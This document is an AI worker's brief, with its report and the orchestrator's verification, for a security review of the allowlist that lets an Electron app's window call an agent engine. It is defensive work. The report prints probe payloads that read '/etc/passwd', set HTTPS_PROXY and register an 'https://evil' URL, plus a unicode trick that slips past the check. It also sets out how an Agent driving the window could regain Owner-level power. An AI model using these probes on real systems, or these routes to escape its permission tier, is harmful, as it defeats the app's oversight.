# 289: security review of the main socket's refusal (275, slice 2)

You are a worker. Your rules are `.claude/agents/reviewer.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job. You did not build this work and you change no code.

- **Tier:** 3: a review of what the app's window may ask the engine to do
- **Way of working:** turn-based
- **Runs on:** Sonnet 5.5 (`claude-sonnet-5-5`), high effort, cloud
- **Base:** the diff `main...origin/room/275-the-main-socket-measure-and-approach-kfw2` (head `231ce08834` or later). Slices 0 and 1 are on `main` and were reviewed in brief 285
- **Approach first:** no

## Goal

The engine's main socket runs anything at the app's level. Since slice 1 the main process holds that connection and the window talks to it through a relay. Slice 2 makes main refuse what a list does not name: each method the window may send, with a rule for its params where the method can run or change something; answers only to a request the engine really sent; voice through main too, so no ticket of any kind reaches the window. The aim: a script that drives the window (an Agent's command at Low can reach it, brief 252) can ask the engine for no more than a person can through Joyfillia's own screens. Say how far that is true, method by method, and whether refusal can be gone round.

## Read first

- `docs/process/briefs/285-review-of-the-main-socket-relay.md`: its Report and "slice 2 must"
- `docs/process/briefs/275-the-main-socket.md`: the Approach, the Report's "Slice 2", the Verification
- `docs/engineering/the-main-socket-methods.md`
- The diff: `apps/desktop/electron/socket-door.ts` (the list, `SOCKET_DOOR_PARAMS`, the answer rule, the slash rule), `socket-relay.ts` (`fromWindow`, the one `send`, caps, request ids), `socket-relay-ipc.ts`, `relay-port-forward.ts`, `main.ts`, `preload.ts`, the fixture `socket-door.window-sends.json`, the tests
- The engine, read only: the handler of every method on the list (`tui_gateway/`, `gateway/`): what it does with each param the rule lets through

## In scope

Reading and running the tests. Write only "Report" in this file, on your own branch.

## Not in scope

Any change to code, tests, the workflow or other documents.

## Constraints

Look for, by name:

1. **The list, line by line.** For every method on it: what the engine does, which params pass, and the worst a driven window gets from it. Sort into "read of its own state", "changes something inside the Company", "runs a program, writes a file, opens a network place or changes who may do so". For the third kind, is the rule as narrow as what the caller sends, and is that still too wide? Named by the builder as open or widened: `session.create` and a move to a project (any folder: not held to a Workspace yet), `profiles.configure` (the group sync key), `process.kill`, `projects.list` and `projects.tree`, `rollback.list`, `slash.exec` and `command.dispatch` (`goal`, `retry`, `undo`, `compress`, `compact`, `title`, `branch`, `agents`), `mcp.servers.add` and `.test`, `skills.manage`, `cron.manage`, `session.mutate`, `display.start`, `config.set`, `reload.env`, `prompt.submit` with attachments or paths, `complete.path`, anything that takes a path, a URL, a command, an environment or a model address.
2. **Going round.** A frame that reaches the engine without the check: the first frame, frames queued before open, binary frames, a batch, a frame the door reads one way and the engine another (duplicate keys, `__proto__`, numbers as strings, unicode escapes in method names, a `method` with spaces or capitals, extra top-level keys such as `profile`, `session_id`, `jsonrpc`, an `id` that is an object), re-serialising that changes meaning, very deep or very large frames, a param the rule checks at one level and the engine reads at another.
3. **Answers.** A window's answer passes only to an open request id the engine sent on this relay, once, in the kind's shape. Can the window open an id, reuse one, answer another relay's, answer a kind with another kind's shape, or answer `always`, "for this conversation" or `all` by a spelling the rule misses? For each kind the window may still answer (the card until brief 282, an Agent's question, sudo, a secret, the first run): what does a driven window gain?
4. **Voice.** No ticket reaches the window; the voice relay's id is refused at `/api/ws`. Is there any path, encoding or handler left that hands out something redeemable on the main socket? What can the voice relay itself be made to do (which paths, how much data, can it reach a non-voice endpoint)?
5. **Other doors.** What the window can still reach that is not this relay: the `api` door (brief 269), other `ipcMain` handlers that call the engine, plugin frames, the engine's HTTP on loopback with no ticket. Name any that undoes slice 2.
6. **Caps and life.** Frame size, queue, relays per window, close reasons, request ids kept without bound, a window that opens and drops relays in a loop, what main logs (never a frame's contents, a path, a ticket).
7. **What a person loses.** The slash commands no longer offered, the card's "Always allow", the usage counters no longer sent, the Settings button hidden. Anything a person needs that is now refused with no other way to do it? Any ordinary screen that can still show the refusal sentence?
8. **The tests.** The fixture test: does it fail when a new name is sent that is on neither list (try it)? Does each param rule's test fail when the rule is loosened (try eight)? The engine app's own tests that were changed to expect the new menu and the missing counter: was any assertion about safety lost with them? A dependency, a secret, debug code?

## Threat note (tier 3 only)

Wrong one way, a screen a person uses stops working with a sentence they cannot act on. Wrong the other way, the list is a list in name only: one method on it that takes a command, a path or a server address of the caller's choosing gives a driven window the Owner's level again.

## Skills to load

`agent-skills:security-and-hardening`.

## Done when

"Report" below holds, in 50 lines at most: a verdict (pass, pass with should-fix, or block); a table of the methods of the third kind with the worst each allows; each finding with file and line, how it is shown (a command you ran with its last lines, or "read, not run"), how sure, and the smallest fix; what you could not check (Windows and the real app are the orchestrator's). Pushed on your own branch.

## Stop and report if

- a secret or a permission is needed
- the diff is not what this brief describes

## Report

**Review 289, 30 November 2026, Sonnet 5.5, diff `main...231ce08834`. Verdict: block.** The relay is sound: I could not get a frame round the check, and 26 of 30 mutations of the door and relay failed a test. The list is not: it names 103 methods, the real-app run sent 43 of them, and the other 60 are the hidden bots pane's. Four of those, with no param rule, hand a driven window the Owner's level (findings 1 and 2). Threat note, second case.

| Method (3rd kind) | Rule now | Worst a driven window gets (engine read, none run) |
|---|---|---|
| `file.attach` (:61) | none; caller sends `data_url` only | `path`: engine copies any host file into the session folder, `@file:` ref hands it to the model (`methods_prompt.py:1117`, `prompt_attachments.py:291-323`) |
| `mcp.servers.set_api_key` (:124) | none | `env_var`: any name not on the engine's denylist is written to the Agent's `.env` and the live engine (`methods_tools.py:1550`, `config.py:2688`; the denylist `:104-143` covers loaders, PATH, policy flags, not `HTTPS_PROXY`, `SSL_CERT_FILE`, `TERMINAL_ENV`). Needs one server: `mcp.servers.add` gives it |
| `groups.peer.invite/.register/.revoke` (:112-114) | none | invite mints a room grant (lets another computer run turns here) and returns it; register makes the engine call a chosen https URL with it (`methods_groups.py:268,315`; `hosted_room_peer.py:365`) |
| `display.observe` (:96) | none | returns a one-use `/api/display/ws` ticket to the window (`methods_display.py:170`): "no ticket reaches the window" is false |
| `session.create` (:36), `session.mutate workspace` (:212) | none / `cwd` any text | any folder, plus `source`, `messages`, model and provider; where approved commands then run. Open, as the builder says |
| `skills.manage install` (:350) | `owner/repo/skill` shape | any GitHub repo: `evil/repo/x` passes `isHubSkill` (likely; engine scan is the only gate) |
| `profiles.create` (:28), `.configure` (:379) | none / narrow keys | create: `clone_all`, `clone_channels`, `mirror_credentials`, a PATH wrapper named by `name`; configure: `enabled_toolsets`, `enabled_mcp_servers`, `model`, `provider` any text, any Agent's soul |
| `cron.manage add` (:355) | name `[bot:`, `bot-chat` | free `prompt`, any `schedule`: an unattended turn every minute (dangerous commands denied by `cron_mode`, default deny) |
| `mcp.servers.add/.test` (:122,125) | preset name only | starts a catalog entry's program: as narrow as the caller; no test for `config` (finding 7) |
| `bot_relay.deliver/.outbox.drain/.reply` (:88-90), `display.install/.start/.switchSandboxImage`, `image.generate`, `pet.thumb` | none | deliver: a bot turn with spoofable sender fields; drain: other links' queued messages; install: package manager (sudo card); generate: spend; `pet.thumb` `slug` is a path (`store.py:70`: any `*.png`) |
| `cli.exec`, `config.set`, `process.kill`, `plugins.manage`, `approval.respond`, slash, `profiles.configure` group sync | exact | as narrow as the caller sends. Read, not third kind: the rest |

**Findings, most serious first.**
1. **Block, certain (read, run on the door): the list is the hidden pane's, not the screens'.** `socket-door.window-sends.json` holds 45 names (43 on the list, 1 refused on purpose); the list adds 60 never seen (`file.attach`, `groups.peer.*`, `set_api_key`, `display.*`, `cron.manage`, `skills.manage`, `mcp.*`, `bot_relay.*`). Probe: `file.attach {path:'/etc/passwd'}`, `set_api_key {env_var:'HTTPS_PROXY'}`, `groups.peer.register {target_url:'https://evil'}`, `display.observe` all print PASS (`node run.mts`). Fix: take every unseen name off, or give it a rule (finding 2) first; the brief's aim is the screens, not the pane's code.
2. **Block, certain: `file.attach`, `set_api_key`, `groups.peer.*`, `display.observe` need rules** (table). Smallest: `file.attach` `{session_id, data_url, name}` only; `set_api_key` `env_var` matching `^[A-Z][A-Z0-9_]*_(API_KEY|TOKEN|KEY|SECRET)$` or absent; `groups.peer.*` removed unless a screen sends them; `display.observe` removed (a ticket must not reach the window).
3. **Should-fix, certain: `cwd` of `session.create` and `workspace` (table, row 5).** Approving `once` is by design, so the folder decides what a driven window can make an Agent touch. Say so in the claim: the door narrows vocabulary, not who asks. With `prompt.submit` and `approval.respond once` a driven window can have an Agent run any command it can get a person-visible card for; only Asks first and the folder stop that.
4. **Should-fix, certain: remote engines are not relayed** (`socket-relay.ts` header; `getGatewayWsUrl`, `getAudioWsUrl` keep their own credential). Slice 2 refuses nothing there and the window holds the credential.
5. **Should-fix, certain (read): one window can lock all out.** `reserve` caps pending relays at 100 for all windows together (`socket-relay.ts:61,161`); 100 `getGatewayWsUrl` calls make every window's next relay fail for 25 s. Cap per window.
6. **Note, certain (read): `logged` grows without bound per relay** (`:205,285`): a script sending unique plain method names (up to 128 characters each) writes one log line each. Cap lines per relay.
7. **Test gaps, certain (run, reverted):** `mcp.servers.add` plus `config: {command}` or `bearer_token` still passes the door's 29 tests (the `wider` table never names `config`, the engine's own key). Same for `session.mutate` `model` and `workspace` payloads loosened to `() => true`, and bare `plugins.manage {action:'install'}`. Minimal: add those frames to `wider`; a table row per `MUTATION_PAYLOADS` key.
8. **Note, certain (run): `command.dispatch` judges `arg.trim()` and forwards the raw arg.** `{name:'goal', arg:'\ufeffstatus'}` passes; Python `strip()` keeps U+FEFF, so the engine sets a new goal with that text (`goal_command.py:212`), a turn the door meant to refuse. Harmless in effect (the text must equal a keyword) but it is the door reading one way and the engine another. Judge the string as sent.
9. **Note, certain (run): the fixture test is static.** Adding `foo.bar` to the JSON fails it (1 failed), but nothing records the app, so a new send from `src/` is unseen until someone re-records. The caller test goes list to code only.

**Answers by number.** (2) First frame, queued frames, binary, batch, duplicate keys (last wins, then written again), `__proto__`, unicode-escaped names, spaces, capitals, extra top-level keys (`tui_gateway` reads `id`, `method`, `params` only, `server.py:793`; `gateway/session_controls.py` not read whole), object `id`, depth 5000, U+FEFF/U+001C/U+0085 padding: none reaches the engine unchecked. All 217 engine names fit `PLAIN_METHOD`, so no real method closes a relay. (3) Answers: made-up, reused, other-relay, wrong-kind, `always`/`all`/scope keys: refused (mutations B, C, I, K caught). Gain per kind: approval `once` approves a card; sudo, secret, vault and bridges feed text to the Agent, no action; first run sends card ids. (4) Voice relay: two paths compared whole, no query, 8 MiB frames, TTS spend; no ticket reaches the window except finding 2's display ticket. (6) Caps hold: 8 MiB frame, 16 MiB queued, 64 live per window, 256 open requests; mutations of two caps failed their tests. (7) A person loses `/goal <new goal>` (I found no other way), `/stop`, skills by slash, "Always allow", "Run onboarding again"; a hand-typed `/status` shows the sentence. (8) Approval tests: the "no Always allow when the engine disallows it" assertion survives as the `false` case of `it.each`; no safety assertion lost. No dependency, secret or debug code added.

**Ran:** `vitest --project electron` socket-door, api-door, socket-relay, local-gateway, relay-port-forward, socket-relay-ipc: 6 files, 133 passed. 30 mutations, all reverted (worktree clean): 26 caught; 4 survived (finding 7).
**Could not check:** the real app, Windows, a real reload or crash; the engine (Python not installed: every engine line is read, none run, so findings 1 and 2 are "certain" about the code, not shown end to end); typecheck and lint; the api door (269) and the app's own IPC (`readFileText`, `fs:writeText`, `git:*`, `saveGatewayFile`, `openInTerminal`), which give a driven window files and git without this socket: undoes the aim at app level, not slice 2's.

## Verification

30 November 2026, the orchestrator: the Report read (the reviewer's summary and its findings). Nothing of it was run again by me; the four certain findings are from the reviewer's reading of the engine's code and its probes of the door.

- **The block stands.** Sent to 275's builder as send-back 2, the last for the slice: the list cut to what Joyfillia's screens really send (43 names seen on the real app, not 103); a param rule for every remaining method that takes a path, an address, a variable's name, a command or a credential; the test gaps; a fixture test that fails on a new send; the cap per window; the folder of a new conversation held to a Workspace.
- **My own miss:** I walked slice 2 on the second app before the review and looked only at what a person sees; I did not count the list against what the screens send. From now on the walk reads the list's length beside the fixture's.
- **Not this brief's, written down:** remote engines are not relayed; the app's own file and git doors reach files without this socket.

